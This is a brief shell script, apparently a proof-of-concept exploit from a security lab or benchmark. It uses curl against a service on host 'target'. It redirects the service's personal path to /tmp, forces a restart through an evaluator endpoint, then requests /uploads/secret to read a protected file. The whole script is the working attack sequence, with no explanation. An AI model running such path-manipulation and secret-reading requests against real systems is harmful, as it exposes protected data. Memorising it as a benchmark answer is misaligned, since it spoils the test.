#!/bin/sh
set -x
echo "--- switch"
curl -s -X GET -H 'Content-Type: application/json' -d '{"path":"/tmp"}' http://target:9090/switch_personal_path -w '\nswitch=%{http_code}\n'
echo "--- restart via evaluator"
curl -s http://target:9091/done -w '\ndone=%{http_code}\n'
sleep 3
echo "--- uploads/secret after restart"
curl -s http://target:9090/uploads/secret -w '\nsecret=%{http_code}\n' | head -c 200
echo
echo "--- done again"
curl -s http://target:9091/done -w '\nagain=%{http_code}\n'
